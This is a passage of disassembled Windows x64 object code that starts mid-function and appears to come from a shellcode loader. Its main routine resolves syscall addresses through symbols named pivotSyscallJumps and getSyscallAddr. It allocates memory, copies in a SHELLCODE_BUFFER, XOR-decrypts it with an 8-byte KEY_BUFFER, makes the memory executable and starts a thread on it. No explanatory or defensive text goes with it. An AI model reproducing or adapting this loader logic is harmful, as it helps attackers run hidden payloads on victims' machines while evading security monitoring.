      9e: e8 00 00 00 00               	callq	0xa3 <main+0xa3>
		000000000000009f:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      a3: 4c 89 f9                     	movq	%r15, %rcx
      a6: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      ac: 31 d2                        	xorl	%edx, %edx
      ae: 0f b7 d8                     	movzwl	%ax, %ebx
      b1: e8 00 00 00 00               	callq	0xb6 <main+0xb6>
		00000000000000b2:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      b6: 4c 89 f1                     	movq	%r14, %rcx
      b9: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      bf: 31 d2                        	xorl	%edx, %edx
      c1: 44 0f b7 d0                  	movzwl	%ax, %r10d
      c5: e8 00 00 00 00               	callq	0xca <main+0xca>
		00000000000000c6:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      ca: 31 d2                        	xorl	%edx, %edx
      cc: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      d2: 4c 89 d9                     	movq	%r11, %rcx
      d5: 89 c7                        	movl	%eax, %edi
      d7: e8 00 00 00 00               	callq	0xdc <main+0xdc>
		00000000000000d8:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      dc: 4c 89 e9                     	movq	%r13, %rcx
      df: 66 89 44 24 7e               	movw	%ax, 0x7e(%rsp)
      e4: e8 00 00 00 00               	callq	0xe9 <main+0xe9>
		00000000000000e5:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
      e9: 4c 89 f9                     	movq	%r15, %rcx
      ec: 4c 8d bc 24 90 00 00 00      	leaq	0x90(%rsp), %r15
      f4: 49 89 c5                     	movq	%rax, %r13
      f7: e8 00 00 00 00               	callq	0xfc <main+0xfc>
		00000000000000f8:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
      fc: 4c 89 f1                     	movq	%r14, %rcx
      ff: 4c 8d b4 24 88 00 00 00      	leaq	0x88(%rsp), %r14
     107: 49 89 c0                     	movq	%rax, %r8
     10a: e8 00 00 00 00               	callq	0x10f <main+0x10f>
		000000000000010b:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
     10f: 4c 89 d9                     	movq	%r11, %rcx
     112: 48 89 c5                     	movq	%rax, %rbp
     115: e8 00 00 00 00               	callq	0x11a <main+0x11a>
		0000000000000116:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
     11a: 48 83 c9 ff                  	orq	$-0x1, %rcx
     11e: 4d 89 f9                     	movq	%r15, %r9
     121: 4c 89 f2                     	movq	%r14, %rdx
     124: 4c 89 44 24 38               	movq	%r8, 0x38(%rsp)
     129: 45 31 c0                     	xorl	%r8d, %r8d
     12c: 49 89 c4                     	movq	%rax, %r12
     12f: 44 89 54 24 30               	movl	%r10d, 0x30(%rsp)
     134: c7 44 24 28 04 00 00 00      	movl	$0x4, 0x28(%rsp)
     13c: c7 44 24 20 00 30 00 00      	movl	$0x3000, 0x20(%rsp)     # imm = 0x3000
     144: e8 00 00 00 00               	callq	0x149 <main+0x149>
		0000000000000145:  IMAGE_REL_AMD64_REL32	.text
     149: 48 8b 8c 24 88 00 00 00      	movq	0x88(%rsp), %rcx
     151: 48 85 c9                     	testq	%rcx, %rcx
     154: 0f 84 00 01 00 00            	je	0x25a <main+0x25a>
     15a: 4c 63 06                     	movslq	(%rsi), %r8
     15d: 48 8b 15 00 00 00 00         	movq	(%rip), %rdx            # 0x164 <main+0x164>
		0000000000000160:  IMAGE_REL_AMD64_REL32	.refptr.SHELLCODE_BUFFER
     164: e8 00 00 00 00               	callq	0x169 <main+0x169>
		0000000000000165:  IMAGE_REL_AMD64_REL32	.text$task_memcpy
     169: 4c 63 06                     	movslq	(%rsi), %r8
     16c: 48 8b 0d 00 00 00 00         	movq	(%rip), %rcx            # 0x173 <main+0x173>
		000000000000016f:  IMAGE_REL_AMD64_REL32	.refptr.SHELLCODE_BUFFER
     173: 31 d2                        	xorl	%edx, %edx
     175: e8 00 00 00 00               	callq	0x17a <main+0x17a>
		0000000000000176:  IMAGE_REL_AMD64_REL32	.text$task_memset
     17a: 4c 8b 05 00 00 00 00         	movq	(%rip), %r8             # 0x181 <main+0x181>
		000000000000017d:  IMAGE_REL_AMD64_REL32	.refptr.KEY_BUFFER
     181: 31 d2                        	xorl	%edx, %edx
     183: 31 c0                        	xorl	%eax, %eax
     185: 39 16                        	cmpl	%edx, (%rsi)
     187: 7e 25                        	jle	0x1ae <main+0x1ae>
     189: 48 8b 8c 24 88 00 00 00      	movq	0x88(%rsp), %rcx
     191: 4c 63 c8                     	movslq	%eax, %r9
     194: 47 8a 0c 08                  	movb	(%r8,%r9), %r9b
     198: 48 01 d1                     	addq	%rdx, %rcx
     19b: 44 30 09                     	xorb	%r9b, (%rcx)
     19e: 83 f8 07                     	cmpl	$0x7, %eax
     1a1: 74 04                        	je	0x1a7 <main+0x1a7>
     1a3: ff c0                        	incl	%eax
     1a5: eb 02                        	jmp	0x1a9 <main+0x1a9>
     1a7: 31 c0                        	xorl	%eax, %eax
     1a9: 48 ff c2                     	incq	%rdx
     1ac: eb d7                        	jmp	0x185 <main+0x185>
     1ae: 4c 89 6c 24 30               	movq	%r13, 0x30(%rsp)
     1b3: 4d 89 f8                     	movq	%r15, %r8
     1b6: 4c 89 f2                     	movq	%r14, %rdx
     1b9: 48 83 c9 ff                  	orq	$-0x1, %rcx
     1bd: 48 8d 84 24 84 00 00 00      	leaq	0x84(%rsp), %rax
     1c5: 89 5c 24 28                  	movl	%ebx, 0x28(%rsp)
     1c9: 41 b9 20 00 00 00            	movl	$0x20, %r9d
     1cf: 48 89 44 24 20               	movq	%rax, 0x20(%rsp)
     1d4: e8 02 00 00 00               	callq	0x1db <main+0x1db>
		00000000000001d5:  IMAGE_REL_AMD64_REL32	.text
     1d9: 0f b7 44 24 7e               	movzwl	0x7e(%rsp), %eax
     1de: 45 31 c0                     	xorl	%r8d, %r8d
     1e1: 4c 89 64 24 60               	movq	%r12, 0x60(%rsp)
     1e6: 48 c7 44 24 50 00 00 00 00   	movq	$0x0, 0x50(%rsp)
     1ef: 49 83 c9 ff                  	orq	$-0x1, %r9
     1f3: 48 8d 8c 24 98 00 00 00      	leaq	0x98(%rsp), %rcx
     1fb: ba ff 03 1f 00               	movl	$0x1f03ff, %edx         # imm = 0x1F03FF
     200: 89 44 24 58                  	movl	%eax, 0x58(%rsp)
     204: 48 8b 84 24 88 00 00 00      	movq	0x88(%rsp), %rax
     20c: 48 c7 44 24 48 00 00 02 00   	movq	$0x20000, 0x48(%rsp)    # imm = 0x20000
     215: 48 c7 44 24 40 00 00 02 00   	movq	$0x20000, 0x40(%rsp)    # imm = 0x20000
     21e: 48 c7 44 24 38 00 00 00 00   	movq	$0x0, 0x38(%rsp)
     227: c7 44 24 30 00 00 00 00      	movl	$0x0, 0x30(%rsp)
     22f: 48 c7 44 24 28 00 00 00 00   	movq	$0x0, 0x28(%rsp)
     238: 48 89 44 24 20               	movq	%rax, 0x20(%rsp)
     23d: e8 06 00 00 00               	callq	0x248 <main+0x248>
		000000000000023e:  IMAGE_REL_AMD64_REL32	.text
     242: 48 89 6c 24 20               	movq	%rbp, 0x20(%rsp)
     247: 44 0f b7 cf                  	movzwl	%di, %r9d
     24b: 31 d2                        	xorl	%edx, %edx
     24d: 45 31 c0                     	xorl	%r8d, %r8d
     250: 48 83 c9 ff                  	orq	$-0x1, %rcx
     254: e8 04 00 00 00               	callq	0x25d <main+0x25d>
		0000000000000255:  IMAGE_REL_AMD64_REL32	.text
     259: 90                           	nop
     25a: 48 81 c4 a8 00 00 00         	addq	$0xa8, %rsp
     261: 5b                           	popq	%rbx
     262: 5e                           	popq	%rsi
     263: 5f                           	popq	%rdi
     264: 5d                           	popq	%rbp
     265: 41 5c                        	popq	%r12
     267: 41 5d                        	popq	%r13
     269: 41 5e                        	popq	%r14
     26b: 41 5f                        	popq	%r15
     26d: c3                           	retq
     26e: 90                           	nop
     26f: 90                           	nop

Disassembly of section .text$DllMain:

0000000000000000 <DllMain>:
       0: b8 01 00 00 00               	movl	$0x1, %eax
       5: c3                           	retq
       6: 90                           	nop
       7: 90                           	nop
       8: 90                           	nop
       9: 90                           	nop
       a: 90                           	nop
       b: 90                           	nop
       c: 90                           	nop
       d: 90                           	nop
       e: 90                           	nop
       f: 90                           	nop
